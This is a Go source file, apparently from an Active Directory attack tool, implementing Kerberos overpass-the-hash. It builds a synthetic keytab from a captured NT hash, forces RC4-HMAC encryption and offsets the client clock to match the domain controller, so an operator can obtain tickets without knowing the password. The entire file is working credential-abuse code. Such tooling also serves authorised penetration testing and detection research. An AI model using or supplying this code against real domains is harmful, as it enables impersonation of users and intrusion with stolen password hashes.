package kerberos

import (
	"bytes"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"time"

	"github.com/go-ldap/ldap/v3"
	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/keytab"
	"github.com/jcmturner/gokrb5/v8/messages"
	"github.com/stingrai-io/stingad/internal/auth"
)

// syncClockOffset reads the DC's clock from LDAP rootDSE.currentTime and sets
// the gokrb5 ClockOffset, so AS/TGS requests succeed despite skew between the
// operator host and the DC (the same compensation impacket/NetExec do).
func syncClockOffset() {
	ctx := auth.GetContext()
	if ctx == nil {
		return
	}
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return
		}
	}
	req := ldap.NewSearchRequest("", ldap.ScopeBaseObject, ldap.NeverDerefAliases,
		0, 0, false, "(objectClass=*)", []string{"currentTime"}, nil)
	res, err := ctx.Conn.Search(req)
	if err != nil || len(res.Entries) == 0 {
		return
	}
	ts := res.Entries[0].GetAttributeValue("currentTime")
	dcTime, err := time.Parse("20060102150405.0Z", ts)
	if err != nil {
		if dcTime, err = time.Parse("20060102150405Z", ts); err != nil {
			return
		}
	}
	messages.ClockOffset = dcTime.Sub(time.Now().UTC())
}

// NewKrbClient builds a gokrb5 client from a password, or — when hash != "" —
// performs overpass-the-hash: the NT hash is used directly as the RC4-HMAC
// (etype 23) Kerberos key via a synthesized in-memory keytab.
func NewKrbClient(username, realm, password, hash string, krb5conf *config.Config, settings ...func(*client.Settings)) (*client.Client, error) {
	// Compensate for clock skew against the DC before any AS/TGS exchange.
	syncClockOffset()
	if hash != "" {
		nthash, err := hex.DecodeString(hash)
		if err != nil {
			return nil, fmt.Errorf("invalid NT hash: %w", err)
		}
		kt, err := keytabFromNTHash(username, realm, nthash)
		if err != nil {
			return nil, fmt.Errorf("build keytab from hash: %w", err)
		}
		// The NT hash only yields an RC4-HMAC (etype 23) key, so force RC4 for
		// AS/TGS exchanges — otherwise the client tries the DC's preferred AES
		// and fails ("matching key not found in keytab ... etype 18").
		krb5conf.LibDefaults.DefaultTktEnctypes = []string{"rc4-hmac"}
		krb5conf.LibDefaults.DefaultTGSEnctypes = []string{"rc4-hmac"}
		krb5conf.LibDefaults.PermittedEnctypes = []string{"rc4-hmac"}
		krb5conf.LibDefaults.DefaultTktEnctypeIDs = []int32{23}
		krb5conf.LibDefaults.DefaultTGSEnctypeIDs = []int32{23}
		krb5conf.LibDefaults.PermittedEnctypeIDs = []int32{23}
		return client.NewWithKeytab(username, realm, kt, krb5conf, settings...), nil
	}
	return client.NewWithPassword(username, realm, password, krb5conf, settings...), nil
}

// keytabFromNTHash builds a one-entry keytab (v2) whose RC4-HMAC key equals the
// NT hash, by constructing the keytab byte format and unmarshaling it (gokrb5's
// AddEntry only derives keys from passwords, not raw hashes).
func keytabFromNTHash(username, realm string, nthash []byte) (*keytab.Keytab, error) {
	be := binary.BigEndian
	body := new(bytes.Buffer)
	// principal: num_components, realm, components..., name_type
	binary.Write(body, be, uint16(1))
	writeKtStr(body, realm)
	writeKtStr(body, username)
	binary.Write(body, be, uint32(1)) // KRB_NT_PRINCIPAL
	// entry body: timestamp, kvno8, keytype, keylen, key, kvno32
	binary.Write(body, be, uint32(time.Now().Unix()))
	body.WriteByte(1)
	binary.Write(body, be, uint16(23)) // RC4-HMAC
	binary.Write(body, be, uint16(len(nthash)))
	body.Write(nthash)
	binary.Write(body, be, uint32(1))

	full := new(bytes.Buffer)
	full.WriteByte(0x05) // keytab first byte
	full.WriteByte(0x02) // version 2
	binary.Write(full, be, uint32(body.Len()))
	full.Write(body.Bytes())

	kt := keytab.New()
	if err := kt.Unmarshal(full.Bytes()); err != nil {
		return nil, err
	}
	return kt, nil
}

func writeKtStr(buf *bytes.Buffer, s string) {
	binary.Write(buf, binary.BigEndian, uint16(len(s)))
	buf.WriteString(s)
}
